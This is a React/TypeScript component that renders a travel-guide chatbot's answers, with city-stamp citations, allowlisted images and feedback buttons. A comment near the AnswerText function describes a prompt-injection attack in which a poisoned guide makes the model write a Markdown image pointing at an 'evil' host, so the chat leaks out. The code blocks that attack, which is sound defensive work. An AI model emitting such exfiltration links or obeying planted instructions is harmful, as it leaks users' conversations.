import Markdown from 'react-markdown';
import { placeOf } from './destinations.ts';
import { IMAGE_PREFIX, mediaUrl, placeImages, type ImageRef } from './image-markers.ts';
import type { Message } from './useChat.ts';

type Props = {
  message: Message;
  onRate: (value: 0 | 1) => void;
};

// The model cites a guide as [france_paris.md]. Turn that into a link to "#cite-<file>" so the
// renderer below can show the city name in its stamp's ink instead of a file name.
const CITATION = /\[([\w-]+\.md(?:\s*,\s*[\w-]+\.md)*)\]/g;
const CITE_PREFIX = '#cite-';

const linkCitations = (text: string) =>
  text.replace(CITATION, (_match, list: string) =>
    list
      .split(/\s*,\s*/)
      .map((source) => `[${placeOf(source).city}](${CITE_PREFIX}${source})`)
      .join(' '),
  );

// Each guide in an answer stamps in its own ink, in the order it is first cited
const INKS = ['blue', 'green', 'violet', 'amber'] as const;
function inksFor(text: string, sources: string[] = []): (source: string) => string {
  const cited = [...text.matchAll(CITATION)].flatMap((m) => (m[1] ?? '').split(/\s*,\s*/));
  const order = [...new Set([...cited, ...sources])];
  return (source) => INKS[Math.max(0, order.indexOf(source)) % INKS.length];
}

function AnswerImage({ image }: { image: ImageRef }) {
  return (
    <span className="answer-image" role="figure" aria-label={image.alt}>
      <img
        src={mediaUrl(image, 1200)}
        srcSet={`${mediaUrl(image, 480)} 480w, ${mediaUrl(image, 1200)} 1200w`}
        sizes="(max-width: 700px) 100vw, 640px"
        width={image.width}
        height={image.height}
        alt={image.alt}
        loading="lazy"
        decoding="async"
      />
      {image.alt && <span className="caption">{image.alt}</span>}
    </span>
  );
}

type AnswerTextProps = {
  text: string;
  inkOf: (source: string) => string;
  images?: ImageRef[];
};

// react-markdown renders Markdown without raw HTML, so a <script> in a document can't run.
// Never add rehype-raw or dangerouslySetInnerHTML here.
// Markdown images are dropped: a poisoned document could make the model write
// ![](https://evil/?q=<chat>), and the browser would load it on its own, sending the chat away.
// Our own pictures come only from the allowlist, through placeImages, as <AnswerImage>.
// Links need a click, and open in a new tab without access to this page.
export function AnswerText({ text, inkOf, images }: AnswerTextProps) {
  const { text: placed, shown } = placeImages(text, images);
  const rendered = new Set<number>(); // per render, never module-level: StrictMode renders twice
  return (
    <div className="answer-text">
      <Markdown
        disallowedElements={['img']}
        components={{
          a: ({ href, title, children }) => {
            // Checked again here: the model could write [x](#image-42) itself to get around placeImages
            if (href?.startsWith(IMAGE_PREFIX)) {
              const image = shown.get(Number(href.slice(IMAGE_PREFIX.length)));
              if (!image || rendered.has(image.id)) return <span>{children}</span>;
              rendered.add(image.id);
              return <AnswerImage image={image} />;
            }
            if (href?.startsWith(CITE_PREFIX)) {
              const source = href.slice(CITE_PREFIX.length);
              return (
                <cite className={`cite ink-${inkOf(source)}`} title={source}>
                  {children}
                </cite>
              );
            }
            return (
              <a href={href} title={title} target="_blank" rel="noopener noreferrer">
                {children}
              </a>
            );
          },
        }}
      >
        {linkCitations(placed)}
      </Markdown>
    </div>
  );
}

function Stamp({ source, ink, index }: { source: string; ink: string; index: number }) {
  const { city, country } = placeOf(source);
  return (
    <li className={`stamp ink-${ink} tilt-${index % 3}`} title={source}>
      <span className="stamp-city">{city}</span>
      {city !== country && <span className="stamp-country">{country}</span>}
    </li>
  );
}

export function MessageView({ message: m, onRate }: Props) {
  if (m.role === 'user') {
    return (
      <article className="question">
        <p>{m.text}</p>
      </article>
    );
  }
  const inkOf = inksFor(m.text, m.sources);
  return (
    <article className="answer" aria-busy={Boolean(m.status)}>
      {m.text && <AnswerText text={m.text} inkOf={inkOf} images={m.images} />}
      {m.status && <p className="status">{m.status}</p>}
      {m.error && (
        <p className="error" role="alert">
          {m.error}
        </p>
      )}
      {(m.sources?.length || m.traceId) && (
        <footer className="answer-footer">
          {m.sources && m.sources.length > 0 && (
            <ul className="stamps" aria-label="From the guides">
              {m.sources.map((s, i) => (
                <Stamp key={s} source={s} ink={inkOf(s)} index={i} />
              ))}
            </ul>
          )}
          {m.traceId && (
            <div className="feedback" role="group" aria-label="Was this answer useful?">
              <button
                aria-label="Useful"
                aria-pressed={m.feedback === 1}
                disabled={m.feedback !== undefined}
                onClick={() => onRate(1)}
              >
                👍
              </button>
              <button
                aria-label="Not useful"
                aria-pressed={m.feedback === 0}
                disabled={m.feedback !== undefined}
                onClick={() => onRate(0)}
              >
                👎
              </button>
            </div>
          )}
        </footer>
      )}
    </article>
  );
}
